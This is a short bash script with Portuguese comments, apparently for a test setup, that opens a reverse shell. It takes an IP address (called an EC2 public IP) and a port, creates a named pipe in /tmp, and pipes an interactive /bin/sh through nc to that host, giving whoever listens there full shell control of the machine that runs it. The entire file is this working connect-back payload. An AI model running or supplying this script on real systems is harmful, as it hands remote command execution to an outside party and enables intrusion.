#!/usr/bin/env bash
# Executar na máquina remota de teste quando o nc não suporta -e.
# Uso: ./connect-back-fifo.sh <IP_PUBLICO_EC2> <PORTA_BORE>
set -euo pipefail

IP="${1:?Uso: $0 <IP_PUBLICO_EC2> <PORTA_BORE>}"
PORT="${2:?Uso: $0 <IP_PUBLICO_EC2> <PORTA_BORE>}"

rm -f /tmp/f
mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc "$IP" "$PORT" > /tmp/f